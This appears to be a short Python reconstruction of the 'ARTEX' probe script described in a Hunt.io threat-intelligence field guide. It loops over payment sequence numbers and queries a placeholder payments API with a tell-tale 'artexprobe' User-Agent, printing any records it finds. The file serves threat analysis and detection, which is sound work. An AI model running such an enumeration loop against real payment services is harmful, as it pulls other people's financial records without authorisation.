"""Reconstructed ARTEX probe script shape from the Hunt.io field guide.

The fleet serves seq2.py and ser.py with a hardcoded artexprobe User-Agent
and drives automated calls against a third-party payments API.
"""
import requests

BASE = "https://api.payments.example/v1"

def check_sequence(start, stop):
    headers = {"User-Agent": "artexprobe", "Accept": "application/json"}
    for seq in range(start, stop):
        resp = requests.post(
            f"{BASE}/payments/{seq}/lookup",
            headers=headers,
            json={"sequence": seq},
            timeout=10,
        )
        if resp.status_code == 200:
            print(seq, resp.json())

if __name__ == "__main__":
    check_sequence(100000, 102000)
